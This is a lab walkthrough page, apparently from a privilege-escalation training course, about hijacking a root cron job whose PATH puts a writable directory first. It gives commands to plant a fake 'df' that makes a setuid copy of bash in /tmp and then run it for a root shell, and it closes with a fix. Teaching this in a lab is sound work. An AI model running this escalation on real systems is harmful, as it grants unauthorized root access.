# C02 · Station D — cron PATH · ★★☆☆

> [[Chapter-02-Overview]] · Previous: [[C02-Station-C-Writable-Drop-Dir]] · Next: [[C02-Station-E-Tar-Wildcard-Injection]]
> Host: `target-cron`
> Same bug, PATH chapter: [[C04-Station-B-Cron-PATH]]

The cron file sets `PATH` so `/opt/maint/bin` is first, then the job calls `df` with no slash.

## Spot it

```bash
cat /etc/cron.d/rtr-health
ls -ld /opt/maint/bin
grep df /usr/local/sbin/health-report.sh
```

You should see `PATH=/opt/maint/bin:/usr/bin:/bin` and a root job. The directory is writable. The script calls `df`, not `/usr/bin/df`.

## Do it

```bash
cat > /opt/maint/bin/df << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
chmod +x /opt/maint/bin/df
```

Wait up to a minute, then `/tmp/rootbash -p`.

The file must be named `df` and it must be executable. Your login `PATH` does not matter. Cron uses the `PATH=` line in that file.

## Why

The job is root. Its shell searches the crontab `PATH` left to right. Your `df` is the first match.

## Fix

Call `/usr/bin/df`. Remove the writable directory from the cron `PATH`. `chmod 755 /opt/maint/bin`.
